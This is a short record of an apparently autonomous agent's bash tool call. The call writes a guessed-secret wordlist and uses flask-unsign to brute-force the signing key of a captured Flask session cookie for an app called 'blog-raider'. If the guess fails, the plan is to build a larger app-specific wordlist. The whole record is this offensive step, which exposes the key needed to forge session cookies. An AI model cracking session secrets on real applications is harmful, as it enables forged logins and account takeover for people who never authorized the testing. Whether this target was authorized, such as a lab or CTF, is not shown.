# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~30s，命中输出Found secret key；否则生成应用相关候选词表再爆破","directly_call_identifier":"alt_wordlist_search_brute","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"ls /usr/share/seclists 2\u003e/dev/null; wc -l /usr/share/dict/words 2\u003e/dev/null; printf 'secret\\nsecret_key\\nsecretkey\\nflask-secret\\nsupersecret\\nblog-raider\\nBlogRaider\\nblograider\\nblogger\\nraider\\nadmin\\ndevelopment\\nchangeme\\npassword\\nkey\\nthis-is-a-secret-key\\nmy-secret-key\\nyour-secret-key\\nflask-secret-key\\nsecret-key\\n' \u003e /tmp/secret_candidates.txt \u0026\u0026 flask-unsign --unsign --cookie '.eJwlzkkOwjAMAMC_5MzBTuKl_QxyvAiuLT0h_g4S84J5t3sdeT7a_jquvLX7M9reODqgbS4coLaApApJ0CN0Y2TqYzLMLuCL2As7FmqQZRBNAVubkgaPrpZQ6i4zrObsJqriUmA9nSsJEUAdMXPpQFetdGq_yHXm8d-M9vkCgc8vDA.atXYkQ.FNXsxIxnsc2xuhL1THz0t9RdhDw' --wordlist /tmp/secret_candidates.txt --no-literal-eval 2\u003e\u00261 | grep -E 'Found|Failed' ; ls /usr/share/dict/ 2\u003e/dev/null","timeout":60}}
```

